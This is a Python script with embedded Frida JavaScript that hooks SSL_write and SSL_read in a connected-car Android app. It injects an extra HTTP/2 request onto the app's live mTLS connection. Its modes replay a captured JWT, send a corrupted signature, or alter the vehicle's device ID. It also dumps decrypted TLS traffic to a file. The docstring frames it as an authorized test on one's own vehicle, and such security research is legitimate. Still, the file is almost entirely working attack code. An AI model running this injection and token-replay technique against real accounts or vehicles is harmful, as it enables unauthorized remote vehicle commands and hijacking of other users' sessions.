"""Authorized test only: inject one extra HTTP/2 request on the app's live mTLS connection.

Modes: replay (same JWT + live body), jwt (corrupted JWT signature), deviceid (fake VIN).
Only use against your own test account/vehicle, with the non-destructive find-car action.
"""
import base64
import json
import os
import sys
import time
from pathlib import Path
from urllib.parse import urlsplit

import frida

HERE = Path(__file__).resolve().parent
REQUEST = json.loads((HERE / "request.local.json").read_text(encoding="utf-8"))


def hp_int(value, prefix_bits):
    max_prefix = (1 << prefix_bits) - 1
    if value < max_prefix:
        return bytes([value])
    out = bytearray([max_prefix])
    value -= max_prefix
    while value >= 128:
        out.append((value % 128) + 128)
        value //= 128
    out.append(value)
    return bytes(out)


def hp_str(raw):
    return hp_int(len(raw), 7) + raw


def literal(name, value):
    # Literal Header Field without Indexing -- New Name (keeps dynamic table untouched)
    return b"\x00" + hp_str(name.encode()) + hp_str(value.encode())


def make_block(jwt_token, body_len):
    parts = urlsplit(REQUEST["url"])
    headers = [
        (b":method", b"POST"),
        (b":path", parts.path.encode()),
        (b":scheme", parts.scheme.encode()),
        (b":authority", parts.netloc.encode()),
        (b"authorization", ("Bearer " + jwt_token).encode()),
        (b"content-type", b"application/json; charset=UTF-8"),
        (b"content-length", str(body_len).encode()),
        (b"accept-encoding", b"gzip"),
        (b"user-agent", b"okhttp/4.11.0"),
    ]
    return b"".join(literal(k.decode(), v.decode()) for k, v in headers)


def main():
    arguments = sys.argv[1:]
    if len(arguments) < 4:
        raise SystemExit("usage: frida_inject_h2.py PID MODE(replay|jwt|deviceid) SECONDS OUT [DELAY_MS]")
    pid = int(arguments[0])
    mode = arguments[1]
    seconds = float(arguments[2])
    out_path = arguments[3]
    delay_ms = int(arguments[4]) if len(arguments) > 4 else 0
    if mode not in ("replay", "jwt", "deviceid"):
        raise SystemExit("bad mode")

    auth = REQUEST["headers"]["authorization"]
    token = auth.split(" ", 1)[1]
    body_len = len(REQUEST["body"].encode("utf-8"))
    valid_block = make_block(token, body_len)
    bad_token = token[:-2] + ("AA" if token[-2:] != "AA" else "BB")
    bad_block = make_block(bad_token, body_len)
    # The live app body is expected to have the same length as the captured one.
    js = r'''
const MODE = __MODE__;
const DELAY_MS = __DELAY__;
const EXPECTED_LEN = __BODY_LEN__;
const VALID_BLOCK = hexToBytes("__VALID__");
const BAD_BLOCK = hexToBytes("__BAD__");
function hexToBytes(h) {
  const a = new Uint8Array(h.length / 2);
  for (let i = 0; i < a.length; i++) a[i] = parseInt(h.substr(i * 2, 2), 16);
  return a;
}
function findSeq(bytes, seq) {
  outer: for (let i = 0; i + seq.length <= bytes.length; i++) {
    for (let j = 0; j < seq.length; j++) if (bytes[i + j] !== seq[j]) continue outer;
    return i;
  }
  return -1;
}
function ascii(s) { const a = []; for (let i = 0; i < s.length; i++) a.push(s.charCodeAt(i)); return a; }
function makeFrame(type, flags, sid, payload) {
  const out = new Uint8Array(9 + payload.length);
  out[0] = (payload.length >> 16) & 255; out[1] = (payload.length >> 8) & 255; out[2] = payload.length & 255;
  out[3] = type; out[4] = flags;
  out[5] = (sid >> 24) & 127; out[6] = (sid >> 16) & 255; out[7] = (sid >> 8) & 255; out[8] = sid & 255;
  out.set(payload, 9);
  return out;
}
function concat(a, b) { const out = new Uint8Array(a.length + b.length); out.set(a); out.set(b, a.length); return out; }
const sslMods = Process.enumerateModules().filter(function (m) { return m.name === 'libssl.so'; });
const BODY_MARK = ascii('{"abilityName"');
const CMD = ascii('CMD_HORNS_FLASH_OPEN');
const DEVICE_MARK = ascii('"deviceId":"');
let bypass = 0, injected = false, sslWriteFn = null, hooks = 0;
const freedSsl = {};
for (const m of sslMods) {
  let exps = [];
  try { exps = m.enumerateExports(); } catch (e) { try { exps = Module.enumerateExports(m.name); } catch (e2) {} }
  for (const e of exps) {
    if (e.name === 'SSL_free') {
      Interceptor.attach(e.address, {
        onEnter: function (args) { try { freedSsl[args[0].toString()] = true; } catch (e) {} }
      });
      continue;
    }
    if (e.name !== 'SSL_write' && e.name !== 'SSL_read') continue;
    hooks++;
    const isWrite = e.name === 'SSL_write';
    if (isWrite) sslWriteFn = new NativeFunction(e.address, 'int', ['pointer', 'pointer', 'int']);
    Interceptor.attach(e.address, {
      onEnter: function (args) {
        try {
          if (!isWrite) {
            if (bypass === 0) { this.isRead = true; this.buf = args[1]; }
            return;
          }
          if (bypass > 0) return;
          const len = args[2].toInt32();
          if (len < 20 || len > 65536) return;
          const raw = new Uint8Array(args[1].readByteArray(len));
          if (injected) return;
          const mark = findSeq(raw, BODY_MARK);
          if (mark < 0 || findSeq(raw, CMD) < 0) return;
          if (raw.length < 9 || raw[3] !== 1 || !(raw[4] & 4)) return;
          const sid = ((raw[5] & 127) << 24) | (raw[6] << 16) | (raw[7] << 8) | raw[8];
          this.inject = {sid: sid, ssl: args[0], body: raw.slice(mark)};
          this.injectBodyLen = raw.length - mark;
        } catch (e) {
          send({type: 'err', where: 'enter', error: String(e)});
        }
      },
      onLeave: function (retval) {
        try {
          if (!isWrite) {
            if (bypass === 0 && this.isRead) {
              const r = retval.toInt32();
              if (r > 0 && r <= 65536) send({type: 'read', len: r}, this.buf.readByteArray(r));
            }
            return;
          }
          if (bypass > 0 || !this.inject) return;
          const inj = this.inject;
          injected = true;
          let body = new Uint8Array(inj.body);
          if (body.length !== EXPECTED_LEN) {
            send({type: 'skip', reason: 'live body length ' + body.length + ' != expected ' + EXPECTED_LEN});
            return;
          }
          if (MODE === 'deviceid') {
            const p = findSeq(body, DEVICE_MARK);
            if (p < 0) { send({type: 'skip', reason: 'deviceId not found'}); return; }
            const idx = p + DEVICE_MARK.length + 16;
            if (idx >= body.length) { send({type: 'skip', reason: 'deviceId offset invalid'}); return; }
            body[idx] = 88; // 'X': same-length nonexistent VIN
          }
          const block = MODE === 'jwt' ? BAD_BLOCK : VALID_BLOCK;
          const newSid = inj.sid + 2;
          const frames = concat(makeFrame(1, 4, newSid, block), makeFrame(0, 1, newSid, body));
          const ptr = Memory.alloc(frames.length);
          ptr.writeByteArray(Array.from(frames));
          const sslKey = inj.ssl.toString();
          const sendInjected = function () {
            if (freedSsl[sslKey]) {
              send({type: 'skip', reason: 'SSL was freed before delayed replay'});
              return;
            }
            bypass++;
            let ret = -1;
            try { ret = sslWriteFn(inj.ssl, ptr, frames.length); } finally { bypass--; }
            send({type: 'injected', mode: MODE, sid: newSid, frames: frames.length, returnValue: ret, delayedMs: DELAY_MS});
          };
          if (DELAY_MS > 0) setTimeout(sendInjected, DELAY_MS); else sendInjected();
        } catch (e) {
          send({type: 'err', where: 'leave', error: String(e)});
        }
      }
    });
  }
}
send({type: 'ready', hooks: hooks, mode: MODE});
'''
    js = (js.replace("__MODE__", json.dumps(mode)).replace("__DELAY__", str(delay_ms)).replace("__BODY_LEN__", str(body_len))
          .replace("__VALID__", valid_block.hex()).replace("__BAD__", bad_block.hex()))

    device = frida.get_usb_device(timeout=15)
    session = device.attach(pid)
    out = open(out_path, "w", encoding="utf-8")

    def on_message(message, data):
        if message.get("type") == "send":
            p = message.get("payload", {})
            if p.get("type") == "read":
                entry = dict(p)
                entry["b64"] = base64.b64encode(data or b"").decode("ascii")
                out.write(json.dumps(entry, ensure_ascii=True) + "\n")
                out.flush()
                preview = (data or b"")[:600].decode("utf-8", "replace").replace("\r", " ")
                print("READ", p.get("len"), repr(preview[:260]), flush=True)
            else:
                print("MSG", json.dumps(p, ensure_ascii=True)[:600], flush=True)
        else:
            print("EVENT", json.dumps(message, ensure_ascii=True)[:600], flush=True)

    script = session.create_script(js)
    script.on("message", on_message)
    script.load()
    end = time.time() + seconds
    while time.time() < end:
        time.sleep(0.2)
    try:
        script.unload()
        session.detach()
    except Exception:
        pass
    out.close()
    os._exit(0)


if __name__ == "__main__":
    main()
